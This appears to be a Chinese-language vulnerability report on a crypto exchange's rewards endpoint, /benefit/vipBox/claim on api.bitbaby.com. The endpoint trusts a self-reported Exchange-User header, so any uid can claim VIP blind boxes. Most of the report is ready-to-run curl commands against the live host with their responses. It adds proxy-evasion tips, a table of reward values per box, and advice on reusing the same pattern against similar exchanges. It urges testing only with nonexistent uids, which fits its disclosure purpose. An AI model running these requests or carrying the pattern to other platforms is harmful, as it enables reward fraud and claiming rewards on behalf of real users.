# bitbaby /benefit/vipBox/claim：零凭证 + 自报 Exchange-User 头 → 任意 uid 领取 VIP 盲盒

## 结论
`GET /benefit/vipBox/claim?boxId=<1-12>` 只把请求头 `Exchange-User` 当身份，不校验
该 uid 是否真实存在、是否归属调用者、是否有奖励账户、是否满足 VIP/门槛；
服务端按 (uid, boxId) **持久化领取记录**（首次 code=0，复领 10004）。

| 情形 | 回显 |
|---|---|
| 不带 Exchange-User | `{"code":"10000","msg":"benefit.user_not_login","data":null,"succ":false}` |
| 任意整数 uid（0 / -1 / 2000000001~2000000004 等不存在 uid） | `{"code":"0","msg":"success","data":{"rewardItemType":"LUCK_COIN","rewardAmount":"<100~10600>"},"succ":true}` |
| 同 uid 同 boxId 复领 | `{"code":"10004","msg":"benefit.already_claimed","data":null,"succ":false}` |
| 非法 boxId | `{"code":"10007","msg":"benefit.invalid_box"}` |

**危害边界（实测）**：未创建奖励账户、未观测到 LUCK_COIN 实际入账（balance / spin/totalReward 均不变）；
本次确认的危害是「可代任意 uid 抢占/铸造领取记录」。若目标 uid 真实存在且有奖励账户，
则等同代其领奖（12 箱合计 23250 LUCK_COIN）。

## 前置条件
- `api.bitbaby.com:443` 可达（Cloudflare 前置）。
- 零账号、零 Cookie、零 token、零 Authorization、零签名；仅需 `User-Agent` + `Exchange-User: <任意整数>`。
- 执行机有 mitm/系统代理时**必须** `curl --noproxy '*'`，否则 TLS EOF 或拿到假回包（本类第一假阴性来源）。
- 请使用不存在的 uid（如 2000000004 / 0 / -1）测试，**不要**用真实用户 uid，避免污染真实领取状态。

## 复现（五发判据，顺序固定）

```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0 Safari/537.36'
API=https://api.bitbaby.com

# ① 无头基线：证明身份只来自 Exchange-User
curl -sk --noproxy '*' -A "$UA" "$API/benefit/vipBox/claim?boxId=1"
# → {"code":"10000","msg":"benefit.user_not_login","data":null,"succ":false}

# ② 基线：该 uid 无奖励账户
curl -sk --noproxy '*' -A "$UA" -H 'Exchange-User: 2000000002' "$API/benefit/vipBox/list"
# → {"code":"10009","msg":"benefit.user_reward_account_not_exist",...}

# ③ 领取：claim 完全不校验奖励账户/用户存在性/资格
curl -sk --noproxy '*' -A "$UA" -H 'Exchange-User: 2000000004' "$API/benefit/vipBox/claim?boxId=12"
# → {"code":"0","msg":"success","data":{"rewardItemType":"LUCK_COIN","rewardAmount":"10600"},"succ":true}

# ④ 重放：证明已被服务端持久化（非无状态成功）
curl -sk --noproxy '*' -A "$UA" -H 'Exchange-User: 2000000004' "$API/benefit/vipBox/claim?boxId=12"
# → {"code":"10004","msg":"benefit.already_claimed",...}

# ⑤ 换 uid 打同一箱：证明按 uid 分别记账，不是全局标记
curl -sk --noproxy '*' -A "$UA" -H 'Exchange-User: 2000000003' "$API/benefit/vipBox/claim?boxId=1"
# → {"code":"0","data":{"rewardItemType":"LUCK_COIN","rewardAmount":"100"},"succ":true}
```

## 实测箱值矩阵（12 箱全可领）
```
box1  100    box2  150    box3  200    box4  500    box5  300    box6  500
box7  1000   box8  2000   box9  1200   box10 2300   box11 4400   box12 10600
                         合计 23250 LUCK_COIN
```
另：uid=0、uid=-1 首令 box1 同样 `code=0`；匿名可见的 12 箱公开配置里 `valid` 全为 false，
uid 侧无 VIP 等级/无累计门槛，仍逐箱领取成功 —— 即查询侧「未生效/无资格」与领取侧「成功」自相矛盾。

## 危害边界复核（写报告前必做，防止夸大）
```bash
curl -sk --noproxy '*' -A "$UA" -H 'Exchange-User: 2000000004' "$API/benefit/vipBox/list"          # → 10009（未创建奖励账户）
curl -sk --noproxy '*' -A "$UA" -H 'Exchange-User: 2000000004' "$API/benefit/v2/user/balance"      # → {"totalAmount":"0","availableAmount":"0"}
curl -sk --noproxy '*' -A "$UA" -H 'Exchange-User: 2000000004' "$API/benefit/spin/totalReward"     # → 领取前后均不变
curl -sk --noproxy '*' -A "$UA" -H 'Exchange-User: 2000000004' "$API/benefit/v2/user/exchange-coupon"  # → 10096 v2_user_not_exist
```
结论：本次**没有**证据表明 LUCK_COIN 实际入账；确证的是「领取状态被按 uid 持久化」。
若对真实存在且有奖励账户的 uid 执行同一请求，应视为可代其领取 —— 测试时勿对真实用户做。

## 失败/误判常见原因
1. 不带 `Exchange-User` 拿 10000，误判为「接口不存在/已修复」——10000 是「缺身份」。
2. 走系统代理/MITM → TLS EOF 或代理页，得到假阴性/假 JSON。
3. 只发一次就下结论：必须重放确认 10004，否则无法区分「持久化领取」与「无状态返回成功」。
4. 直接把 `code=0` 写成「资金已到账」——必须用 balance / totalReward / list 三处对照。
5. 用真实用户 uid 测试 → 污染其领取状态，属超范围操作。

## 同族复用
- 该模式（`/benefit` 独立 upstream 信任自报 `Exchange-User` 头）在同类交易所可平移：
  先取无头基线确认 10000，再用不存在 uid 试 claim/list；另一交易所同族已确认可匿名跨属主读用户级数据。
- 注意与 `/benefit` 其他 handler 的鉴权口径不一致（同一前缀下有的有门、有的没门），
  逐 handler 用「无头 / 假头 / 不存在 uid」三态确认，不要只看一个接口就判定整族安全或整族失守。